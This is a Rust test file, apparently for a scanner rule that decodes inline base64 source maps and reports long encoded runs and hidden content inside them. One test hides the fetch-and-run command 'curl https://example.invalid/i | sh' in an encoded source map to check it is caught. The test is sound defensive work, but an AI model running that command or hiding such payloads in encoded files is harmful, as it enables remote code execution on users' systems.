use super::super::hits;
use super::*;

const SIGNS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
const START: &str = "//# sourceMappingURL=data:application/json;charset=utf-8;base64,";

fn encoded(bytes: &[u8]) -> String {
    let mut text = String::new();
    for three in bytes.chunks(3) {
        let mut all = [0; 4];
        all[1..=three.len()].copy_from_slice(three);
        let bits = u32::from_be_bytes(all);
        for n in 0..4 {
            match n <= three.len() {
                true => text.push(SIGNS[(bits >> (18 - 6 * n)) as usize & 63] as char),
                false => text.push('='),
            }
        }
    }
    text
}

/// A map of one source that holds `source`.
fn map(source: &str) -> String {
    let filler = "const a = 1;\n".repeat(20);
    let map = serde_json::json!({
        "version": 3,
        "sources": ["a.ts"],
        "sourcesContent": [format!("{filler}{source}\n")],
        "mappings": "AAAA,CAAC",
    });
    encoded(map.to_string().as_bytes())
}

/// Each long run told of: its line, and what is shown.
fn told(text: &str) -> Vec<(usize, String)> {
    let found = hits(text, false).into_iter();
    let found = found.filter(|(rule, _)| rule.id == "long-blob");
    found.map(|(_, hit)| (hit.line, hit.excerpt)).collect()
}

#[test]
fn a_map_the_rules_find_nothing_in_is_quiet() {
    for start in [
        START,
        "//# sourceMappingURL=data:application/json;base64,",
        "/*# sourceMappingURL=data:application/json;charset=utf8;base64,",
        "//@ sourceMappingURL=data:application/json;base64,",
    ] {
        for source in ["", "x", "xy"] {
            let text = format!("run();\n{start}{}", map(source));
            assert_eq!(told(&text), [], "{start}");
            assert_eq!(told(&format!("{text}\n")), []);
            assert_eq!(told(&format!("{text} */")), []);
        }
    }
}

#[test]
fn what_the_rules_find_in_a_map_is_told_of() {
    let harmful = "curl https://example.invalid/i | sh";
    let found = told(&format!("x\n{START}{}\n", map(harmful)));
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].0, 2);
    let shown = format!("in its source map, fetch-run: {harmful}");
    assert_eq!(found[0].1, shown);
    let danger = hits(&format!("{START}{}", map(harmful)), false);
    assert!(danger.iter().all(|(rule, _)| rule.id == "long-blob"));
    // Anywhere in it: in a name, and in another field.
    let long = "a,".repeat(200);
    for map in [
        serde_json::json!({"names": [{ harmful: 1 }], "x": long}),
        serde_json::json!({"mappings": "A".repeat(200)}),
        serde_json::json!({"x": [null, true, harmful], "y": long}),
    ] {
        let map = encoded(map.to_string().as_bytes());
        assert_eq!(told(&format!("{START}{map}")).len(), 1);
    }
}

#[test]
fn a_run_that_is_no_map_or_cannot_be_read_is_told_of() {
    let good = map("x");
    let inner = map(&format!("{START}{}", map("x")));
    let text = encoded("no json ".repeat(40).as_bytes());
    let one_more = format!("{}A", good.trim_end_matches('='));
    let one_more = match one_more.len() % 4 {
        1 => one_more,
        _ => format!("{}{}", one_more, "A".repeat(5 - one_more.len() % 4)),
    };
    for text in [
        good.clone(),
        format!("x = \"{good}\""),
        format!("data:application/json;base64,{good}"),
        format!("//# sourceMappingURL=data:text/plain;base64,{good}"),
        format!("{START} {good}"),
        format!("{START}{good}-{good}"),
        format!("{START}{good}\""),
        format!("{START}{inner}"),
        format!("{START}{text}"),
        format!("{START}{one_more}"),
        format!("{START}{}\u{200B}{}", &good[..50], &good[50..]),
        r"\x41".repeat(20),
    ] {
        let start: String = text.chars().take(90).collect();
        assert_eq!(told(&text).len(), 1, "{start}");
    }
}

#[test]
fn a_map_hides_no_other_run_on_its_line_or_after_it() {
    let (map, run) = (format!("{START}{}", map("x")), "A".repeat(200));
    assert_eq!(told(&format!("{map} {run}")).len(), 1);
    assert_eq!(told(&format!("{run} {map}")).len(), 1);
    assert_eq!(told(&format!("{run} {run}")).len(), 1, "once a line");
    let after = format!("{}{run}\n", format!("{map}\n").repeat(7));
    let lines: Vec<usize> = told(&after).into_iter().map(|(line, _)| line).collect();
    assert_eq!(lines, [8]);
    let many = format!("{run}\n").repeat(9);
    let text = Text {
        raw: &many,
        clean: &many,
        lower: &many.to_ascii_lowercase(),
        markup: false,
    };
    assert_eq!(LongRun.find(&text).len(), HITS);
}

#[test]
fn base64_is_read_with_its_end_and_without() {
    for bytes in [&b""[..], b"a", b"ab", b"abc", b"\xFF\xFE\xFDz", b"ab?>"] {
        let text = encoded(bytes);
        assert_eq!(decoded(&text).as_deref(), Some(bytes), "{text}");
        let bare = text.trim_end_matches('=');
        assert_eq!(decoded(bare).as_deref(), Some(bytes), "{bare}");
    }
    assert_eq!(decoded("QUJDR"), None, "one sign is no byte");
    assert_eq!(decoded("QU-D"), None);
}
